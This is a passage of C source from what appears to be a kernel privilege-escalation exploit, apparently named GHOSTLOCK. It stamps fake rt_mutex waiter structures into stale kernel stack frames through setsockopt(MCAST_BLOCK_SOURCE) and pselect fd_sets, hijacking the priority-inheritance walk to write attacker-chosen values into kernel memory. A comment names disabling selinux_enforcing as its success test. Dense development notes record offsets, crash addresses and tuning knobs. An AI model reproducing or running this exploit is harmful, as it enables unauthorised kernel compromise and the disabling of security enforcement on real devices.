   * only matter once the loop runs, and in the failing case it never does.
   *
   * Safe for the same reason the resets above are safe: a route only starts
   * once the previous one is finished (punch_consume_go is cleared first). */
  atomic_store(&consumer_release_ack, 0);
  atomic_store(&consumer_done_seq, 0);

  int walk_id = (int)++g_mcast_walk_seq;
  int attempts = mcast_route_attempts();
  long restamp_rounds = mcast_restamp_rounds();
  long restamp_base = mcast_restamps;
  /* restamp= is reported HERE, before the stamp, on purpose.
   *
   * The arm-verification criterion for GHOSTLOCK_MCAST_RESTAMP used to be the
   * restamps= field of "mcast route done=..." -- but that line only prints when
   * the route COMPLETES, and a route that dies inside the PI walk never gets
   * there.  Measured 2026-10-08: three archived attempts, zero "restamps="
   * lines, i.e. the arm could not be verified on exactly the attempts that
   * matter.  Anything an archive must be able to read has to be printed before
   * the stamp. */
  /* ---- waiter->task: MUST be a task whose +0x884 (pi_lock) is a real, free
   * lock.  The PI walk's terminal action is
   *     try_to_wake_up(waiter->task, waiter->wake_state, 0)
   * (disassembled dace 5.15.144: rt_mutex_adjust_prio_chain+0x1380,
   *  ldr x0,[x8,#48] ; ldr w1,[x8,#64] ; bl try_to_wake_up).
   * wake_state is stamped 0, so `!(p->state & 0)` is always true and the wake
   * is a NO-OP -- but only after raw_spin_lock_irqsave(&p->pi_lock) has spun
   * on p+0x884.  The owner pool hands us kernel-task ADDRESSES, and a
   * false-positive/stale one is not a task_struct at all => BRK
   * (pc queued_spin_lock_slowpath+0x308, lr try_to_wake_up+0x404, x0=task+0x884;
   * measured 2026-10-13 on walk#3 and on walk#1 once the pool degraded).
   * Upstream stamps slide_init_task() in the skb route (util.cpp:367/398) and
   * the planted page task in the mcast route -- both always-valid.  Use the
   * static one.  GHOSTLOCK_WTASK=pool restores the old (broken) behaviour. */
  uint64_t mcast_stamp_task = (uint64_t)SLIDE_INIT_TASK;
  {
    const char *wt = getenv("GHOSTLOCK_WTASK");
    if (wt && *wt && strcmp(wt, "pool") == 0) mcast_stamp_task = (uint64_t)fake_task;
  }
  pr_info("mcast route enter walk#%d self=%d cpu=%d waiter_tid=%d page=%016zx "
          "lock=%016zx task=%016zx target=%016zx value=%016zx off=%u "
          "attempts=%d probe=%d restamp=%ld\n",
          walk_id, (int)syscall(SYS_gettid), sched_getcpu(),
          atomic_load(&waiter_tid), page_base, fake_lock, mcast_stamp_task,
          pselect_custom_target, tree_right, off, attempts,
          mcast_probe, restamp_rounds);
  /* The waiter's lock/task words go into the stamp too, and a crash at
   * rt_mutex_adjust_prio_chain+0x1b0 (ldar w8,[x27] with x27==0) means the walk
   * read `waiter->lock == 0`.  Printing what we actually handed the kernel is
   * the only way to tell "we stamped a zero" from "the stamp was rewritten after
   * we wrote it" -- both were live hypotheses on 2026-10-04 22:06, where the
   * crashing thread was the W2 second shot's consumer (same page, slot 1). */
  pr_info("mcast shape=%c tri=%u pc=%016zx right=%016zx left=%016zx "
          "lock=%016zx task=%016zx\n",
          shape_b ? 'B' : 'A', tri, tree_pc, tree_right, tree_left,
          (uintptr_t)fake_lock, (uintptr_t)fake_task);
  log_sync();

  int route_ok = 0;
  int prev_ret = 0;
  int prev_errno = 0;
  for (int i = 1; i <= attempts && !route_ok; i++) {
    int calls_before = atomic_load(&consumer_calls);
    int success_before = atomic_load(&consumer_success);

    unsigned char stamp[MCAST_STAMP_LEN];
    memset(stamp, 0, sizeof(stamp));
    /* Calibration probe (GHOSTLOCK_MCAST_PROBE=1): every qword becomes its own
     * canonical, unmapped *user* address
     *     marker(k) = 0x00000000DEAD0000 | k            (k = qword index)
     * The walk dereferences whatever waiter field it reaches first, faults on
     * the marker, and the Oops prints it verbatim, so
     *     k = fault & 0xffff  ->  buffer_offset = 8*k  ->  off = 8*k - field
     * -- no pt_regs, no Ein, no frame-length arithmetic at all.  (The previous
     * `(i>>3)<<12` encoding overlapped the 0xDEAD0000 tag and was therefore
     * undecodable; keep the tag in bits 16..31 and the index in bits 0..7.) */
    if (mcast_probe) {
      for (unsigned i = 0; i + 8 <= sizeof(stamp); i += 8)
        put64(stamp, i, 0xDEAD0000ULL | (uint64_t)(i >> 3));
      /* probe=2: markers EVERYWHERE (so the kernel's copy_from_user covers the
       * whole buffer exactly as it does for probe=1) but with the two words the
       * walk actually dereferences set to REAL values:
       *     waiter+0x30 = SLIDE_INIT_TASK   (a valid task)
       *     waiter+0x38 = fake_lock         (a valid lock)
       * If the walk then completes (`route won`, no Oops), the copy length is
       * content-dependent and the plain stamp -- which leaves most of the
       * buffer zero -- never reaches waiter+0x38 at all.  That single fact
       * explains every failed fix of 2026-10-14: restamp round count, restamp
       * duty cycle (measured 99% on 2026-10-14 15:38, shot fx2) and the idle
       * wait bounds all assume the word is ours-but-stale, when in fact it is
       * never written.
       *   fault addr 0xDEAD00kk  => the geometry/offset measurement mode
       *   no fault at all        => the copy-length hypothesis is TRUE */
      if (mcast_probe == 2) {
        put64(stamp, off + 0x30, mcast_stamp_task);
        put64(stamp, off + 0x38, (uint64_t)fake_lock);
      }
    } else {
      /* Byte-for-byte upstream's shape (devref payload_builder.cpp
       * encode_multicast_waiter + multicast_waiter_stamp):
       *   waiter+0x00 = (target - 8) & ~3   RED, so ____rb_erase_color never
       *                                     runs and rb_erase_cached() falls
       *                                     straight into __rb_change_child()
       *   waiter+0x08 = value               the child that gets hooked in
       *   waiter+0x10..0x2f = 0
       *   waiter+0x30 = fake_task
       *   waiter+0x38 = fake_lock */
      /* GHOSTLOCK_MCAST_STAMP=port restores this port's original behaviour
       * (a node triple written into the stamp).  UPSTREAM DOES NOT DO THIS.
       * route/multicast_waiter_route.cpp only calls encode_multicast_waiter(),
       * which writes exactly two words -- waiter+task_offset and
       * waiter+lock_offset -- and then overwrites stamp+8 with AF_UNSPEC.  The
       * crafted rb_node is NOT in the stamp: it lives in the payload page
       * (payload_builder writes {pc=value,right=0,left=target} there), and the
       * walk reaches it through lock->waiters.rb_leftmost, which is also page
       * content.  Writing a triple here instead clobbers 24 bytes upstream
       * deliberately leaves zero -- and only "works" by accident when the
       * conditional branch of __rb_change_child() happens to pick the target. */
      /* DEFAULT = this port's triple (measured: removing it makes W1 oops, so
       * on this device's page layout the stamp really does carry the node).
       * GHOSTLOCK_MCAST_STAMP=upstream selects upstream's variant, which writes
       * only task/lock -- kept for A/B, NOT for use. */
      /* The fill runs for EVERY route: the copy-length is content-dependent
       * and without it the walk never reaches our words (that was the whole
       * +0x1b0 residual).  The shape branch below then overwrites the triple
       * and the task/lock words, so the fill only supplies length + the
       * fields we do not explicitly set. */
        const char *fe = getenv("GHOSTLOCK_MCAST_FILL");
        /* ALL ROUTES (2026-10-16): the fill makes the kernel copy the whole
         * buffer so the walk really reads our stamped words -- f1 measured it
         * moving the crash from `waiter->lock == 0` (the word never landed) to
         * stamp+0xE8.  But applied to EVERY route it cost W1 outright (0/5), so
         * it is now restricted to the same-page SECOND store, which is the only
         * slot-1 route there is (main.c select_route_slot(1)) and exactly the
         * walk that has never survived. */
        if (fe && *fe && g_route_slot == 1) {
          long n = strtol(fe, NULL, 0);
          if (n < 0) n = 0;
          if (n > (long)sizeof(stamp)) n = (long)sizeof(stamp);
          /* GHOSTLOCK_MCAST_FILL_LOCK=1 fills with a VALID lock pointer instead
           * of the probe markers.  Measured 2026-10-15 (shot f1): with fill=264
           * the kernel finally copies the whole buffer and the walk really does
           * read our stamp -- but it then dereferences whatever it finds at
           * waiter+0x88 (stamp+0xE8), which a marker makes fault at
           * 0xdead001d.  Filling every unspecified slot with fake_lock lets the
           * walk keep dereferencing something valid, so the NEXT fault names the
           * next field it actually needs. */
          uint64_t fillv = 0xDEAD0000ULL;
          const char *fl = getenv("GHOSTLOCK_MCAST_FILL_LOCK");
          if (fl && *fl && strcmp(fl, "0") != 0) {
            /* "lock" -> fake_lock (a valid rt_mutex), "task" -> fake_task (a
             * valid task_struct).  Measured 2026-10-15: f1 (markers) showed the
             * walk's first unspecified deref is stamp+0xE8; filling the tail with
             * fake_lock (f2/t1) only moved the 0-read elsewhere, so that slot
             * probably wants a TASK, not a lock. */
            if (strcmp(fl, "task") == 0) fillv = (uint64_t)fake_task;
            else                           fillv = (uint64_t)fake_lock;
          }
          /* GHOSTLOCK_MCAST_FILL_TAIL=<hexoff>: keep MARKERS below that stamp
           * offset (so any field the walk reads there faults informatively) and
           * fill from it upward with fake_lock.  Measured 2026-10-15 (f1): the
           * walk's first dereference of an unspecified stamp word is at
           * stamp+0xE8 (waiter+0x88) -- but filling EVERYTHING with fake_lock
           * (f2) changed the walk's path and it died on a 0 read out of the
           * page instead.  The tail split isolates 0xE8: markers below it still
           * name themselves, the tail lets the walk continue past 0xE8. */
          long tail = -1;
          const char *te = getenv("GHOSTLOCK_MCAST_FILL_TAIL");
          if (te && *te) tail = strtol(te, NULL, 0);
          for (long i = 0; i + 8 <= n; i += 8) {
            int use_lock = (fillv != 0xDEAD0000ULL) && (tail >= 0 && i >= tail);
            uint64_t v = use_lock ? (uint64_t)fake_lock
                                  : (fillv | (fillv == 0xDEAD0000ULL
                                              ? (uint64_t)(i >> 3) : 0));
            put64(stamp, i, v);
          }
          /* GHOSTLOCK_MCAST_LOCK_SLOTS: upstream's 5.15 profile declares
           * geometry mcast_lock_slots_offset=128 (0x80), lock_slot_count=12,
           * lock_slot_stride=8 -- TWELVE lock pointers inside the stamped
           * buffer that the port never wrote at all.  f1 measured the walk's
           * first undefined dereference at stamp+0xE8, which is exactly
           * lock_slots[1] (0x80 + 8): the kernel was reading OUR buffer, in a
           * field the port left empty.  Write them with the stamped lock so the
           * walk has something valid to follow. */
          const char *ls = getenv("GHOSTLOCK_MCAST_LOCK_SLOTS");
          if (ls && *ls && strcmp(ls, "0") != 0) {
            long want = strtol(ls, NULL, 0);
            if (want < 0) want = 0;
            if (want > 32) want = 32;
            /* Only slots that FIT are written: the array starts at off+0x80 and
             * the stamp buffer is MCAST_STAMP_LEN (264) bytes, so slots beyond
             * (264 - (off+0x80))/8 would have run off the end of the buffer and
             * smashed adjacent stack locals.  Upstream's profile says 12 slots,
             * but with waiter_off=96 only 5 of them are inside the buffer. */
            long room = ((long)sizeof(stamp) - ((long)off + 0x80)) / 8;
            if (room < 0) room = 0;
            long cnt = want < room ? want : room;
            for (long i = 0; i < cnt; i++)
              put64(stamp, (size_t)off + 0x80 + (size_t)i * 8, (uint64_t)fake_lock);
            pr_warning("mcast lock_slots=%ld/%ld (room=%ld) @+%zx -> %016zx each\n",
                       cnt, want, room, (size_t)off + 0x80,
                       (size_t)(uintptr_t)fake_lock);
          }
          pr_warning("mcast fill=%ld -> %s in [0,%ld), zeros beyond\n", n,
                     fillv == 0xDEAD0000ULL ? "markers" : "fake_lock", n);
        }

      const char *stamp_env = getenv("GHOSTLOCK_MCAST_STAMP");
      /* SLOT 1 ALWAYS TAKES THE UPSTREAM BRANCH (2026-10-16).  The copy-length
       * fill lives in that branch, and the fill is what makes the kernel copy the
       * whole buffer so the walk really reads our stamped words (f1: the crash
       * moved off `waiter->lock == 0`).  Slot 0 (every stage's first route) keeps
       * the port's proven triple, because upstream's shape on slot 0 cost W1
       * outright (0/5). */
      int stamp_port = (g_route_slot == 0) &&
                       !(stamp_env && (*stamp_env == 'u' || *stamp_env == 'U'));
      if (stamp_port) {
        put64(stamp, off + tri + 0x00, tree_pc);
        put64(stamp, off + tri + 0x08, tree_right);
        if (shape_b) put64(stamp, off + tri + 0x10, tree_left);
      } else {
        /* ---- BISECT THE COPY-LENGTH CONTROL FIELD ---------------------
         * Measured 2026-10-14: with every qword a marker the walk DOES read
         * stamp[0x98] as waiter->lock (probe=1 faulted on the marker at
         * 0xdead0013; probe=2's x27 was our fake_lock and the walk ran on into
         * rb_erase), but with the shipped mostly-zero stamp it reads 0.  So a
         * field in this buffer decides how much of it the kernel copies into
         * its stack local.  GHOSTLOCK_MCAST_FILL=N writes the probe markers
         * into [0,N) and leaves [N,264) zero; our five words are written AFTER
         * it, so fill=264 is byte-for-byte probe=2's shape plus gf_numsrc=1.
         *   N=264 -> signal expected    N=0 -> no signal
         * Signal = the Oops shows x27 == our fake_lock (or no Oops at all).
         * Default 0 keeps the shipped behaviour byte-identical. */
        uint16_t unspec = 0; /* AF_UNSPEC */
        memcpy(stamp + 8, &unspec, sizeof(unspec));
      }
      /* NO payload node is mirrored into pi_tree_entry on the upstream shape.
       * It looked necessary (that branch writes no node), but shot k3 -- the ONE
       * run whose same-page second store actually LANDED ('second write
       * routed=1', restamps=12, no panic) -- had NO node there, only the fill
       * markers plus the lock_slots array.  With the node mirrored in, shot A1
       * (which landed W1 *and* W2 and forked the witness worker, the deepest run
       * on this device) died inside walk#3, i.e. the second store.  Reverted to
       * k3's exact stamp. */
      put64(stamp, off + 0x30, mcast_stamp_task);
      put64(stamp, off + 0x38, (uint64_t)fake_lock);
      /* waiter #2 lives at waiter+0x50 -> task@+0x80, lock@+0x88.  Written last
       * so the fill cannot clobber them. */
      if (g_route_slot == 1 &&
          getenv("GHOSTLOCK_MCAST_FILL") && *getenv("GHOSTLOCK_MCAST_FILL")) {
        put64(stamp, off + 0x80, (uint64_t)fake_task);
        put64(stamp, off + 0x88, (uint64_t)fake_lock);
      }
    }

    /* Every kernel entry on this thread has to happen BEFORE the stamp.  Once
     * setsockopt() returns, the 264 stamped bytes sit in the dead
     * futex_wait_requeue_pi frame at absolute stack depth
     * [Ein+0x250, Ein+0x358] and the consumer's PI walk reads waiter+0x38 out
     * of it from another core.  Any *deep* syscall issued here rewrites that
     * region -- write()/fsync() especially, the f2fs writeback path reaches far
     * below Ein+0x358 -- and that is precisely why the earlier rounds read
     * stale filesystem pointers at waiter+0x38 (r40 0xffffff8004a44380,
     * r41 0xffffff8018963480) instead of our lock word.  Upstream only ever
     * calls sched_yield() (shallow) in this window, so the per-attempt
     * diagnostics are printed here, on the NEXT attempt, and the window itself
     * is pure user space. */
    pr_info("mcast route seq=%d walk#%d lock=%016zx prev_ret=%d prev_errno=%d "
            "calls=%d success=%d restamps=%ld self=%d cpu=%d\n",
            i, walk_id, fake_lock, prev_ret, prev_errno, calls_before,
            success_before, mcast_restamps - restamp_base,
            (int)syscall(SYS_gettid), sched_getcpu());
    log_sync();

    errno = 0;
    int ret = setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp,
                         (socklen_t)sizeof(stamp));
    prev_ret = ret;
    prev_errno = errno;
    /* Publish the result through the out-of-band channel: printing it here
     * would re-enter the kernel and destroy the stamp.  The consumer thread
     * reads these and logs them. */
    atomic_store(&route_stamp_ret, ret);
    atomic_store(&route_stamp_errno, prev_errno);

    /* ===== pure user space from here until the consumer's walk =========
     * ... except for the re-stamps below, which WRITE this same frame and
     * nothing else (see the MCAST_RESTAMP note above the route).  A bare
     * `yield` spin guarantees no kernel entry at all, but it does not stop the
     * kernel from running on this thread anyway -- a timer tick preempts a
     * spinning thread, and the scheduler's frames rewrite the stamped slot.
     * (GHOSTLOCK_SELF_ADJUST is gone: when this thread adjusts itself the
     * chain's own 0xa0 frame covers depth [0x420,0x4c0], which contains
     * waiter+0x38 at 0x4b0, so the stamp is *always* clobbered in that mode --
     * it can never show anything.) */
    atomic_store(&punch_consume_go, i);
    long rounds = mcast_restamp_rounds();
    if (rounds <= 0) {
      for (long spin = 0; spin < MCAST_POST_SETSOCKOPT_HOLD; spin++)
        __asm__ volatile("yield" ::: "memory");
    } else {
      /* The ack is published BEFORE the consumer's sched_setattr(), and the
       * consumer re-fires for as long as `punch_consume_go == seq` -- so the
       * go flag must be cleared the moment this seq is committed.  That is
       * what keeps this to ONE WALK PER LOCK (fops.c, "A walk is DESTRUCTIVE
       * to the lock it lands on"): a second walk on the same lock makes
       * rt_mutex_top_waiter() read an rb_leftmost left by the first one and
       * trip BUG_ON(w->lock != lock).  Clearing here rather than after the
       * loop changes nothing about that rule; it just keeps the re-stamps --
       * which are what ack detection is now racing with -- off the critical
       * path.  Restamping does NOT count as a walk: it re-writes the same 264
       * bytes of a dead stack frame and the walk is what consumes them. */
      int committed = 0;
      long round = 0;
      /* ---- DUTY-CYCLE PROBE (diagnostic, 2026-10-14) --------------------
       * The failure we are hunting is `waiter->lock == 0` at
       * rt_mutex_adjust_prio_chain+0x1b0, and the only way that word can be 0
       * while we wrote a non-zero fake_lock into it is that the slot is not
       * ours at the instant the walk reads it.  Two candidate reasons: (a) a
       * restamp's own setsockopt() occupies the slot between its entry and its
       * copy_from_user, so the walk must not land there; (b) the frame depth
       * is not what off=0x60 assumes.
       *
       * (a) is measurable without touching the kernel: clock_gettime() goes
       * through the vDSO on arm64, so it costs no syscall and cannot itself
       * rewrite the frame.  These counters are FILE-SCOPE (not locals) so the
       * consumer can report them on its `consumer FIRE` line -- which is
       * printed BEFORE sched_setattr(), i.e. before the walk that may crash.
       * That is the whole point: the interesting measurement is the one from
       * the run that died, and a line printed after the loop never gets there.
       *
       * A ~30% duty is the smoking gun for (a); a ~97% duty kills it. */
      gl_duty_sc_ns = gl_duty_sp_ns = 0;
      gl_duty_sc_n = 0;
      for (; round < rounds; round++) {
        if (!committed && atomic_load(&consumer_release_ack) == i) {
          atomic_store(&punch_consume_go, 0);
          committed = 1;
        }
        if (atomic_load(&consumer_done_seq) == i) break;
        /* Measured only under GHOSTLOCK_DIAG: four vDSO clock reads per round
         * are ~4% of a 2000-yield round, and the shell fallback is not to be
         * perturbed for the sake of a counter nobody is reading. */
        struct timespec _a, _b;
        if (g_diag) clock_gettime(CLOCK_MONOTONIC, &_a);
        for (long spin = 0; spin < mcast_restamp_spin(); spin++)
          __asm__ volatile("yield" ::: "memory");
        if (g_diag) {
          clock_gettime(CLOCK_MONOTONIC, &_b);
          gl_duty_sp_ns += (unsigned long long)(_b.tv_sec - _a.tv_sec) * 1000000000ULL +
                   (unsigned long long)(_b.tv_nsec - _a.tv_nsec);
          clock_gettime(CLOCK_MONOTONIC, &_a);
        }
        (void)setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp,
                         (socklen_t)sizeof(stamp));
        if (g_diag) {
          clock_gettime(CLOCK_MONOTONIC, &_b);
          gl_duty_sc_ns += (unsigned long long)(_b.tv_sec - _a.tv_sec) * 1000000000ULL +
                   (unsigned long long)(_b.tv_nsec - _a.tv_nsec);
          gl_duty_sc_n++;
        }
      }
      if (!committed) atomic_store(&punch_consume_go, 0);
      mcast_restamps += round;
    }
    /* =================================================================== */

    tcp_wait_for_consumer_idle(i);

    int calls = atomic_load(&consumer_calls);
    int success = atomic_load(&consumer_success);
    if (calls <= calls_before || success <= success_before) continue;
    /* consumer fired: the PI walk derefed the crafted waiter and stored */
    pr_info("mcast route won seq=%d walk#%d lock=%016zx\n", i, walk_id,
            fake_lock);
    route_ok = 1;
    route_last_step = 0;
    route_last_errno = 0;
  }

  atomic_store(&punch_consume_go, 0);
  close(fd);
  if (!route_ok && route_last_step == 0) route_last_step = 55;
  pr_info("mcast route done=%d calls=%d success=%d step=%d errno=%d "
          "restamps=%ld\n",
          route_ok, atomic_load(&consumer_calls),
          atomic_load(&consumer_success), route_last_step, route_last_errno,
          mcast_restamps);
  log_sync();
}

static int route_delay_usec(int attempt) {
  if (!(active_offsets && active_offsets->compact_waiter)) {
    (void)attempt;
    /* let select set up its stack frame before the PI walk */
    return PSELECT_ENTER_DELAY_USEC;
  }
  const char *forced = getenv("PSELECT_DELAY_USEC");
  if (forced && *forced) {
    char *end = NULL;
    long value = strtol(forced, &end, 0);
    if (end != forced && !*end && value >= 0 && value <= 2000000) {
      return (int)value;
    }
  }
  static const int delays[] = {
    50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
  };
  return delays[(attempt - 1) % 8];
}

static void compact_timeout_values(long *sec, long *usec) {
  *sec = 1;
  *usec = 0;
  const char *s = getenv("PSELECT_TIMEOUT_OVERRIDE_USEC");
  if (!s || !*s) {
    return;
  }
  char *end = NULL;
  errno = 0;
  long value = strtol(s, &end, 0);
  if (!errno && end != s && !*end && value >= 0) {
    *sec = value / 1000000;
    *usec = value % 1000000;
  }
}

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

uint64_t fdset_get_word(const fd_set *set, int word) {
  const unsigned long *bits = (const unsigned long *)set;
  return bits[word];
}

static int pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
}

static int pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

static int pselect_waiter_shift(void) {
  /* PSELECT_WAITER_WORD_SHIFT (-2) is upstream's 6.1/6.6 GKI value.  The
   * fd_set -> kernel-stack geometry depends on the pselect6 frame layout,
   * which is not the same on 5.15, so make it sweepable: the oracle is
   * whether W1's store flips selinux_enforcing. */
  const char *e = getenv("GHOSTLOCK_PSELECT_SHIFT");
  if (e && *e) return atoi(e);
  return active_offsets ? active_offsets->pselect_waiter_shift
                        : PSELECT_WAITER_WORD_SHIFT;
}

static void pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int global_word = pselect_waiter_shift() + waiter_word;
  int placed = pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    pr_warning("pselect cannot place %s waiter_word=%d global_word=%d "
               "words_per_set=%d nfds=%d\n",
               name, waiter_word, global_word, words_per_set,
               PSELECT_ROUTE_NFDS);
  }
}

void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  /* every bit lands on the read end so select/pselect parks the full window */
  (void)write_fd;
  int high_read = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_read < 0) {
    pr_warning("pselect F_DUPFD read errno=%d\n", errno);
    return;
  }
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(high_read, fd);
    }
  }
  close(high_read);
  dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

static int standard_io_backup[3] = {-1, -1, -1};

void reserve_standard_io(void) {
  for (int fd = 0; fd < 3; fd++) {
    if (standard_io_backup[fd] >= 0) continue;
    int backup = fcntl(fd, F_DUPFD, PSELECT_ROUTE_NFDS + 64);
    if (backup < 0) {
      pr_warning("standard io backup failed fd=%d errno=%d\n", fd, errno);
    } else {
      standard_io_backup[fd] = backup;
    }
  }
}

static void restore_standard_io(void) {
  for (int fd = 0; fd < 3; fd++) {
    if (standard_io_backup[fd] < 0) continue;
    dup2(standard_io_backup[fd], fd);
  }
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  int words_per_set = pselect_words_per_set();
  int compact = active_offsets && active_offsets->compact_waiter;

  struct pselect_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  };

  if (compact) {
    /* 6.1 compact write route.  Each bit set here does double duty: it makes
     * open_selected_fds() dup2 a parked read end onto that fd (so the waiter
     * stays parked), and the same bit pattern IS the word the kernel copies
     * into its stack fd_set local inside core_sys_select().  pselect_waiter_
     * shift() slides the waiter_word index onto that local, so the table below
     * is the overlay payload: tree_pc/tree_left and pi_pc/pi_left carry
     * {pc = value, left = target}, and word 9 is waiter->lock.  This is the
     * same shape as upstream main and dev's select_stack_route.cpp compact
     * table; it does NOT go through prepare_skb_payload(). */
    uint64_t relink_pc = fake_right ? fake_right : fake_parent;
    uint64_t relink_left = fake_right ? pselect_custom_target : fake_left;
    struct pselect_waiter_word words[] = {
      {2, relink_pc, "tree_pc"},
      {3, 0, "tree_right"},
      {4, relink_left, "tree_left"},
      {5, relink_pc, "pi_pc"},
      {6, 0, "pi_right"},
      {7, relink_left, "pi_left"},
      {8, fake_task, "task"},
      {9, fake_lock, "lock"},
      {10, ((uint64_t)FAKE_WAITER_PRIO << 32) | 3, "wake_prio"},
      {11, 0, "deadline"},
      {12, 0, "ww_ctx"},
    };
    for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
      struct pselect_waiter_word *w = &words[i];
      pselect_put_waiter_word(
          in, out, ex, words_per_set, w->word, w->value, w->name);
    }
  } else {
    /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
    struct pselect_waiter_word words[] = {
      {2, 0, "tree_pc"},
      {3, 0, "tree_right"},
      {4, 0, "tree_left"},
      {5, 1, "tree_prio"},
      {6, 0, "tree_deadline"},
      {7, 0, "pi_parent"},
      {8, 0, "pi_right"},
      {9, 0, "pi_left"},
      {10, 1, "pi_prio"},
      {11, 0, "pi_deadline"},
      {12, fake_task, "task"},
      {13, fake_lock, "lock"},
      {14, 3, "wake_state"},
    };
    for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
      struct pselect_waiter_word *w = &words[i];
      pselect_put_waiter_word(
          in, out, ex, words_per_set, w->word, w->value, w->name);
    }
  }
}

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    route_last_step = 30;
    route_last_errno = 0;
    pr_warning("pselect route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  struct timespec route_t0;
  clock_gettime(CLOCK_MONOTONIC, &route_t0);
  int pipefd[2];
  SYSCHK(pipe(pipefd));

  int compact_route = active_offsets && active_offsets->compact_waiter;
  int attempts = compact_route ? PSELECT_CFI_ROUTE_ATTEMPTS : 1;
  long compact_timeout_sec;
  long compact_timeout_usec;
  if (compact_route) {
    compact_timeout_values(&compact_timeout_sec, &compact_timeout_usec);
  }

  int calls = 0;
  int success = 0;
  int winner = 0;
  int leak_fds = 0;
  for (int attempt = 1; attempt <= attempts; attempt++) {
    if (compact_route && attempt > 1) {
      /* lost race clobbers the page, respray re-derives fake_* too */
      page_base = prepare_good_kernel_page();
      if (!page_base || !fake_lock || !fake_fops) {
        route_last_step = 35;
        route_last_errno = errno;
        pr_warning("pselect retry page prepare failed attempt=%d\n", attempt);
        break;
      }
    }

    /* park on a never-ready timerfd so the waiter stays stale on the
     * pselect stack for the consumer window */
    int block_fd = (int)syscall(SYS_timerfd_create, CLOCK_MONOTONIC, 0);
    if (block_fd < 0) {
      pr_warning("pselect timerfd_create failed errno=%d; using pipe read end\n",
                 errno);
      block_fd = pipefd[0];
    }
    int high_read = fcntl(block_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 16);
    if (high_read < 0) {
      route_last_step = 31;
      route_last_errno = errno;
      pr_warning("pselect F_DUPFD read errno=%d\n", errno);
      if (block_fd != pipefd[0]) {
        close(block_fd);
      }
      close(pipefd[0]);
      close(pipefd[1]);
      return;
    }

    fd_set in;
    fd_set out;
    fd_set ex;
    prepare_pselect_fdsets(&in, &out, &ex);
    pr_info("pselect route setup attempt=%d/%d shift=%d page=%016zx "
            "fake_lock=%016zx fake_w0=%016zx fake_task=%016zx "
            "in0=%016llx in3=%016llx out0=%016llx ex0=%016llx "
            "ex1=%016llx ex2=%016llx ex3=%016llx\n",
            attempt, attempts, pselect_waiter_shift(),
            page_base, fake_lock, fake_w0, fake_task,
            (unsigned long long)fdset_get_word(&in, 0),
            (unsigned long long)fdset_get_word(&in, 3),
            (unsigned long long)fdset_get_word(&out, 0),
            (unsigned long long)fdset_get_word(&ex, 0),
            (unsigned long long)fdset_get_word(&ex, 1),
            (unsigned long long)fdset_get_word(&ex, 2),
            (unsigned long long)fdset_get_word(&ex, 3));
    log_sync();

    /* The route may replace low fds, including stdout and stderr. */
    reserve_standard_io();
    open_selected_fds(&in, &out, &ex, high_read, pipefd[1]);
    close(high_read);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    int delay_usec = route_delay_usec(attempt);
    atomic_store(&main_route_delay_usec, delay_usec);
    atomic_store(&punch_consume_go, attempt);

    pr_info("pselect pre-select attempt=%d/%d compact=%d +%.0fms\n",
            attempt, attempts, compact_route, fops_elapsed_ms(&route_t0));
    errno = 0;
    int ret;
    if (compact_route) {
      struct timespec ts = {
        .tv_sec = compact_timeout_sec,
        .tv_nsec = compact_timeout_usec * 1000,
      };
      ret = pselect(PSELECT_ROUTE_NFDS, &in, &out, &ex, &ts, NULL);
    } else {
      /* non-compact stays on select with its 200ms timeout */
      struct timeval timeout = {
        .tv_sec = PSELECT_TIMEOUT_SEC,
#ifdef PSELECT_TIMEOUT_USEC
        .tv_usec = PSELECT_TIMEOUT_USEC,
#else
        .tv_usec = 0,
#endif
      };
      ret = select(PSELECT_ROUTE_NFDS, &in, &out, &ex, &timeout);
    }
    int saved_errno = errno;
    restore_standard_io();
    pr_info("pselect post-select attempt=%d/%d compact=%d +%.0fms ret=%d\n",
            attempt, attempts, compact_route, fops_elapsed_ms(&route_t0), ret);
    atomic_store(&punch_consume_go, 0);

    /* RMGP pattern, wait out the consumer before closing the fds. The PI walk
     * runs on its CPU with the crafted waiter on the stack */
    int consumer_stuck = 0;
    if (atomic_load(&consumer_inflight) != 0) {
      for (int i = 0; i < 2000 && atomic_load(&consumer_inflight) != 0; i++) {
        usleep(1000);
      }
      consumer_stuck = atomic_load(&consumer_inflight) != 0;
    }

